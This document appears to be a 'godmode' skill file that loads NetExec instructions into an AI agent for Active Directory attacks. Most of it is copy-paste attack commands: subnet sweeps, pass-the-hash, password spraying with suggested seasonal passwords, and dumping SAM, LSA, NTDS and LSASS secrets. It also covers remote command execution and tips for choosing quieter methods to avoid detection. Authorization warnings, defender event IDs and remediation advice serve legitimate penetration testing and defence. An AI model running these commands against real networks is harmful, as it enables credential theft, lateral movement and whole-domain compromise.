---
name: godmode-netexec
description: "NetExec (nxc, the maintained successor to CrackMapExec) for authorized internal network and Active Directory assessment: sweep and authenticate across SMB, LDAP, WinRM, MSSQL, RDP, SSH, FTP, VNC and WMI; validate credentials and spray safely, enumerate hosts/shares/users/groups/policies, find signing-disabled relay targets, dump SAM/LSA/NTDS, and run post-exploitation modules. Load when triaging an internal subnet, validating a credential set, spraying within lockout policy, hunting for SMB-signing-off relay targets, or dumping secrets with NetExec/CrackMapExec."
version: "1.2.0"
last_verified: "2026-12-25"
category: active-directory
surface: "Internal network / Active Directory"
severity: high
difficulty: intermediate
triggers:
  - "netexec"
  - "nxc"
  - "crackmapexec"
  - "cme smb"
  - "password spray windows"
  - "smb signing check"
  - "dump sam lsa ntds"
tags:
  - active-directory
  - smb
  - credential-access
  - enumeration
  - lateral-movement
mitre:
  - T1110.003
  - T1021.002
  - T1003.002
  - T1003.003
  - T1135
  - T1087.002
cwe:
  - CWE-308
  - CWE-521
owasp: []
capec:
  - CAPEC-49
tools:
  - netexec
  - crackmapexec
  - impacket
  - bloodhound
prerequisites:
  - godmode-rules-of-engagement
  - godmode-ad-recon
related:
  - godmode-kerberoasting
  - godmode-relay-poisoning
  - godmode-dcsync-dcshadow
  - godmode-credential-access
authorization: required
sources:
  - title: "NetExec — official documentation (wiki)"
    url: "https://www.netexec.wiki/"
    kind: docs
  - title: "NetExec — GitHub repository"
    url: "https://github.com/Pennyw0rth/NetExec"
    kind: tool
  - title: "The Hacker Recipes — Movement / SMB / CrackMapExec-NetExec"
    url: "https://www.thehacker.recipes/"
    kind: research
  - title: "MITRE ATT&CK — T1110.003 Password Spraying"
    url: "https://attack.mitre.org/techniques/T1110/003/"
    kind: standard
  - title: "HackTricks — Pentesting SMB / 445"
    url: "https://book.hacktricks.xyz/network-services-pentesting/pentesting-smb"
    kind: research
  - title: "NetExec v1.4.0 'smoothoperator' release notes (timeroast, mssql_coerce)"
    url: "https://www.netexec.wiki/news/v1.4.0-smoothoperator"
    date: "2025"
    kind: docs
  - title: "NetExec v1.3.0 'needforspeed' release notes (coerce_plus)"
    url: "https://www.netexec.wiki/news/v1.3.0-needforspeed"
    date: "2025"
    kind: docs
  - title: "SecuraBV — Timeroast (MS-SNTP computer-account hashes)"
    url: "https://github.com/SecuraBV/Timeroast"
    kind: tool
---

# NetExec (nxc) — Internal Network & AD Swiss-Army Knife

NetExec (`nxc`) is the actively-maintained fork of CrackMapExec: one tool to sweep a subnet, validate credentials across many protocols, enumerate AD, find relay targets, dump secrets, and run modules. It is the fastest way to turn "a credential and a CIDR" into a map of where that credential works and what it unlocks.

> **Authorization:** Spraying and authentication sweeps can lock out accounts and trip detections. Confirm the target CIDRs, the account-lockout policy, and the test window before running anything. See `godmode-rules-of-engagement`. Dumping NTDS/LSA is high-impact — gate it.

## Quick Workflow

1. **Null/guest sweep** the scope to map hosts, names, SMB signing, and OS.
2. **Validate** any credential you hold (password, NT hash, Kerberos ticket) — see where it is `(Pwn3d!)` (local admin).
3. **Enumerate** shares, users, password policy, loggedon-users, and the domain via LDAP.
4. **Spray carefully** inside the lockout policy once you know it.
5. **Harvest** on hosts where you are admin: SAM/LSA, then NTDS on a DC.
6. **Feed** findings to BloodHound and to relay/Kerberos skills.

---

## Reconnaissance & Surface Mapping

```bash
# host + SMB signing + OS sweep (signing:False = relay candidate)
nxc smb 10.0.0.0/24
nxc smb 10.0.0.0/24 --gen-relay-list relay_targets.txt   # signing-disabled hosts

# who answers LDAP/WinRM/MSSQL/RDP
nxc ldap 10.0.0.0/24
nxc winrm 10.0.0.0/24
nxc mssql 10.0.0.0/24
nxc rdp 10.0.0.0/24 --nla-screenshot   # grab pre-auth RDP screens where allowed
```

`signing:False` hosts are your NTLM-relay targets — hand them to `godmode-relay-poisoning`.

---

## Detection & Triage: Credential Validation

```bash
# password
nxc smb 10.0.0.10 -u jdoe -p 'Winter2026!'
# NT hash (pass-the-hash)
nxc smb 10.0.0.10 -u jdoe -H aad3b435b51404eeaad3b435b51404ee:<nthash>
# whole subnet with one cred; (Pwn3d!) marks local admin
nxc smb 10.0.0.0/24 -u jdoe -p 'Winter2026!'
# domain creds (append domain; use --local-auth for local accounts)
nxc smb 10.0.0.0/24 -u jdoe -p 'Winter2026!' -d corp.local
nxc smb 10.0.0.10 -u administrator -p 'Pass' --local-auth
```

Read the tags: `[+] corp.local\jdoe` = valid; `(Pwn3d!)` = admin on that host; `STATUS_LOGON_FAILURE` = bad cred; `STATUS_ACCOUNT_LOCKED_OUT` = **stop**, you are hurting accounts.

---

## Enumeration

```bash
nxc smb 10.0.0.10 -u jdoe -p 'pw' --shares            # readable/writable shares
nxc smb 10.0.0.10 -u jdoe -p 'pw' --users --groups    # domain users/groups
nxc smb 10.0.0.10 -u jdoe -p 'pw' --pass-pol          # LOCKOUT POLICY — read before spraying
nxc smb 10.0.0.10 -u jdoe -p 'pw' --loggedon-users --sessions
nxc smb 10.0.0.10 -u jdoe -p 'pw' --rid-brute         # user enum via RID cycling (even as guest sometimes)
nxc ldap  dc01 -u jdoe -p 'pw' --bloodhound -c all --dns-server 10.0.0.1   # feed BloodHound
nxc ldap  dc01 -u jdoe -p 'pw' --kerberoasting kerb.txt --asreproast asrep.txt
nxc smb 10.0.0.10 -u '' -p ''                          # null session
nxc smb 10.0.0.10 -u guest -p ''                       # guest
```

## Spraying (inside the lockout policy)

```bash
# 1) ALWAYS read the policy first
nxc smb dc01 -u validuser -p 'pw' --pass-pol
# 2) one password across many users, then WAIT out the observation window
nxc smb dc01 -u users.txt -p 'Autumn2026!' --continue-on-success
# 3) common high-signal pattern: password == username (pass the same file to -u and -p)
nxc smb dc01 -u users.txt -p users.txt --no-bruteforce --continue-on-success  # single host only with --no-bruteforce
```

Spray **one** password per observation window across the user list — never many passwords per user (that triggers lockout). Seasons+year, `CompanyName1!`, and `username` itself are the highest-yield guesses.

## Credential & Secret Harvesting (admin required — high impact)

```bash
# local secrets on a host you own
nxc smb 10.0.0.10 -u admin -p 'pw' --sam        # local SAM hashes
nxc smb 10.0.0.10 -u admin -p 'pw' --lsa        # LSA secrets, cached domain creds
# domain database on a Domain Controller (Domain Admin / DCSync rights)
nxc smb dc01 -u da -p 'pw' --ntds                # DRSUAPI (stealthier) by default
nxc smb dc01 -u da -p 'pw' --ntds vss            # VSS snapshot method
# dump DPAPI / LSASS via modules
nxc smb 10.0.0.10 -u admin -p 'pw' -M lsassy
nxc smb 10.0.0.10 -u admin -p 'pw' --dpapi
```

Dumping NTDS = the whole domain's hashes. Treat it as a crown-jewel action: explicit authorization, and store output encrypted. See `godmode-dcsync-dcshadow` and `godmode-credential-access`.

## Execution & Modules

```bash
nxc smb 10.0.0.10 -u admin -p 'pw' -x 'whoami /all'           # cmd (via wmiexec/smbexec/atexec)
nxc smb 10.0.0.10 -u admin -p 'pw' -X '$PSVersionTable'        # powershell
nxc smb 10.0.0.10 -u admin -p 'pw' --exec-method atexec        # pick quieter exec method
nxc smb 10.0.0.0/24 -u admin -p 'pw' -M spider_plus            # crawl shares for secrets
nxc -L                                                          # list all modules
```

## Command Arsenal

The commands above cover the common flow. The **full, copy-paste arsenal** — the complete protocol sweep + auth matrix (smb/ldap/winrm/mssql/ssh/rdp/wmi/ftp/vnc/nfs), SMB + LDAP enumeration, the spray matrix, SAM/LSA/NTDS (DRSUAPI/VSS/backup_operator) + LSASS/DPAPI harvesting, exec & lateral methods, share spidering, the coercion modules (`coerce_plus`, `mssql_coerce`, `webdav`), `timeroast`, and DB/output/credential-reuse — is in [`arsenal.md`](arsenal.md). Load it when you need the full set.

## Bypass Playbook / OPSEC

NetExec is loud by default — the game is picking the quietest protocol/exec method per action and staying inside the lockout policy. The full playbook — spray-safety math, the exec-method footprint table (`smbexec`/`wmiexec`/`atexec`/`mmcexec` → their event IDs), secret-dump signatures, protocol/auth hygiene, and quiet-first ordering — is in [`bypasses.md`](bypasses.md).

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique / change | Notes / Source |
|---|---|---|
| ongoing | **Migrate CME → NetExec** | CrackMapExec is unmaintained; `nxc` is the active fork with more protocols/modules (NetExec docs) |
| 2025 | **`coerce_plus` module (v1.3.0)** — fires PetitPotam/DFSCoerce/MSEven/ShadowCoerce/PrinterBug from one module | pairs with `godmode-relay-poisoning`; `-M coerce_plus -o LISTENER=...` |
| 2025 | **`timeroast` module (v1.4.0)** — unauthenticated MS-SNTP request returns computer-account hash-derived MACs (hashcat **31300**, `--username`, hashcat v7+) | credential-less; legacy/pre-created accounts occasionally crack (SecuraBV) |
| 2025 | **`mssql_coerce` + new MSSQL modules (v1.4.0)**; **`backup_operator`** NTDS dump without full DA | widens coercion and privileged-dump surface |
| ongoing | `--gen-relay-list` signing sweep | one-step discovery of NTLM-relay targets (SMB signing not required) |
| ongoing | LDAP `--bloodhound -c all` + `-M ldap-checker` | collect BloodHound data and read LDAP signing/channel-binding posture without separate tools |
| ongoing | Built-in `--kerberoasting` / `--asreproast` | roast straight from nxc, then crack offline (see those skills) |

Tool capabilities move fast — confirm flags against the current `nxc --help` and the wiki rather than from memory; verify any CVE against the vendor advisory.

## Proving Impact (Safe PoC)

- Demonstrate credential validity and `(Pwn3d!)` on one representative host; a single `whoami /all` is enough proof of admin.
- For secret access, show that you *can* reach SAM/NTDS on one target rather than dumping and exfiltrating the whole domain; redact hashes in the report.

## Detection / Defender View

- **SMB sweeps / spraying:** bursts of Windows Security **4625** (failed logon) across many accounts from one source, **4624** type 3 successes, and **4648** explicit-cred logons. Spraying shows one password attempt per account in a tight window.
- **Secret dumps:** NTDS via DRSUAPI shows DC replication (**4662** with the DS-Replication-Get-Changes GUIDs) from a non-DC principal; `--sam/--lsa` and exec methods create service installs (**7045**), named-pipe/`ADMIN$` writes, and Sysmon process-create for `wmiexec`/`atexec`/`smbexec` patterns.
- **Hunt:** one host authenticating to many hosts over 445 quickly; remote scheduled-task creation (**4698**); honeypot/decoy accounts tripped by RID-brute or spraying.

## Remediation

- Enforce **SMB signing** everywhere (kills relay); disable SMBv1.
- Strong **account-lockout** + smart lockout / banned-password lists; alert on spray patterns across accounts.
- **LAPS** so local admin hashes don't pass; deny lateral local-admin logon (Deny access from network for local accounts).
- Tier-0 isolation and Protected Users for DAs; monitor DRSUAPI replication from non-DCs; restrict `ADMIN$`/remote-exec to admin tiers.

## Engagement Cheatsheet

```bash
nxc smb 10.0.0.0/24                                  # map + signing
nxc smb 10.0.0.0/24 -u u -p p                        # where does the cred work (Pwn3d!)
nxc smb dc01 -u u -p p --pass-pol                     # read lockout BEFORE spraying
nxc smb dc01 -u users.txt -p 'Season2026!' --continue-on-success
nxc ldap dc01 -u u -p p --bloodhound -c all --dns-server 10.0.0.1
nxc smb dc01 -u da -p p --ntds                        # (gated) domain hashes
```

## Pitfalls & OPSEC

- Read `--pass-pol` before any spray; lockouts are loud, disruptive, and can breach the ROE.
- `--local-auth` for local accounts; otherwise nxc treats the user as domain.
- Default exec method varies by host config — if one fails (`smbexec`/`wmiexec`/`atexec`), try another; each has a different footprint.
- `--ntds` and `-x` are high-signal; prefer quieter enumeration until you need them.

## Key References

- ATT&CK T1110.003, T1021.002, T1003.002/.003, T1135, T1087.002.
- NetExec docs — https://www.netexec.wiki/ ; repo — https://github.com/Pennyw0rth/NetExec
- NetExec release notes — v1.4.0 (timeroast/mssql_coerce), v1.3.0 (coerce_plus) — https://www.netexec.wiki/
- SecuraBV Timeroast — https://github.com/SecuraBV/Timeroast
- The Hacker Recipes — https://www.thehacker.recipes/
- HackTricks — Pentesting SMB — https://book.hacktricks.xyz/network-services-pentesting/pentesting-smb
- Companion files: [`arsenal.md`](arsenal.md) (full protocol/module matrix), [`bypasses.md`](bypasses.md) (OPSEC/footprint).
